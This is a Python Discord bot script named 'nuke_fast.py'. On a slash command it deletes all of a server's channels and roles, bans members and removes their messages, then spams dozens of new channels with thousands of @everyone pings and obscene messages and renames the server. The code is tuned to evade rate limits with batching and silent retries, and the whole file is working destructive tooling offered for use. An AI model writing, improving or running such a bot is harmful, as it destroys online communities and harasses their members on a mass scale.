# language: Python, file: nuke_fast.py
# Final nuke bot — tightest pacing + ping flood + silent retry.
# Channel names: all identical "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂" (no numbers)
# Every channel pinged 100x with @everyone @here + GIF.

import asyncio
import os
import sys

import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"     # no number suffix — all identical
ROLE_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"
GIF_URL = "https://tenor.com/lnY9nliO0Bu.gif"
PING_MSG = f"# GET FUCKED BY DOFTS\n{GIF_URL}\n@everyone @here"

PINGS_PER_CHANNEL = 100
CHANNEL_COUNT = 90
ROLE_COUNT = 80


async def safe_send(channel, content):
    """Send with silent retry on 429 / transient errors. Never raises."""
    for attempt in range(3):
        try:
            await channel.send(content, allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True))
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                retry = getattr(e, "retry_after", 1.0)
                await asyncio.sleep(retry)
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.3)
    return False


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=2):
    """Run ops in parallel batches. Retries individual failures."""
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        retry = getattr(e, "retry_after", 1.0)
                        await asyncio.sleep(retry)
                        continue
                    raise
            raise RuntimeError("retries exhausted")

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    # ── 1. CHANNEL DELETE — tightest the bucket allows (8 @ 0.6s) ──
    channels = list(guild.channels)
    async def del_ch(ch):
        await ch.delete(reason=f"nuke by {invoker}")
    stats["channels_deleted"], _ = await run_batched(
        del_ch, channels, batch_size=8, sleep_between=0.6, max_retries=2
    )

    # ── 2. ROLE DELETE — strict bucket (4 @ 1.0s, 0.2s item stagger) ──
    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await r.delete(reason=f"nuke by {invoker}")
    stats["roles_deleted"], _ = await run_batched(
        del_role, roles, batch_size=4, sleep_between=1.0, per_item=0.2, max_retries=2
    )

    # ── 3. BANS — 6 @ 0.8s ──────────────────────────────────────────
    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await m.ban(reason=f"nuke by {invoker}", delete_message_days=7)
    stats["banned"], _ = await run_batched(
        ban_member, targets, batch_size=6, sleep_between=0.8, per_item=0.15, max_retries=2
    )

    # ── 4. CHANNEL CREATE + PING FLOOD ──────────────────────────────
    # Each channel: 100 pings fired in parallel after creation.
    # Total = 60 channels × 100 pings = 6000 @everyone @here pings.
    # Discord will rate-limit individual channels, safe_send retries.
    async def make_and_flood(_n):
        ch = await guild.create_text_channel(CHANNEL_NAME)
        await asyncio.sleep(0.1)
        # fire 100 pings — batched 20 at a time so we don't queue 6000 at once
        for burst in range(0, PINGS_PER_CHANNEL, 20):
            size = min(20, PINGS_PER_CHANNEL - burst)
            await asyncio.gather(*(safe_send(ch, PING_MSG) for _ in range(size)))
        return ch

    stats["channels_created"], _ = await run_batched(
        make_and_flood, list(range(CHANNEL_COUNT)),
        batch_size=3, sleep_between=0.5, max_retries=1
    )

    # ── 5. ROLE CREATE ──────────────────────────────────────────────
    async def make_role(_n):
        return await guild.create_role(
            name=ROLE_NAME, colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)),
        batch_size=4, sleep_between=1.0, per_item=0.2, max_retries=2
    )

    # ── 6. GUILD RENAME ─────────────────────────────────────────────
    try:
        await guild.edit(name="GET FUCKED BY DOFTS")
    except (discord.Forbidden, discord.HTTPException):
        pass

    # ── 7. FINAL ANNOUNCEMENT FLOOD ─────────────────────────────────
    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            burst = f"{PING_MSG}\n**by** {invoker}\n" + \
                    f"del: {stats['channels_deleted']} ch / {stats['roles_deleted']} rl · " + \
                    f"banned: {stats['banned']}"
            await asyncio.gather(*(safe_send(announcement_ch, burst) for _ in range(30)))
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message("need Administrator.", ephemeral=True)
        return

    view = ConfirmView(interaction.user)
    await interaction.response.send_message(
        f"⚠️ **NUKE** — target: **{interaction.guild.name}**\n"
        f"Click YES within 30s to proceed.",
        view=view, ephemeral=False,
    )

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(content="cancelled.")
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(content="💀 nuking…")
    stats = await nuke(interaction.guild, interaction.user)

    try:
        await interaction.user.send(f"nuke summary: {stats}")
    except discord.Forbidden:
        pass


@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[nuke] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")


if __name__ == "__main__":
    bot.run(TOKEN)
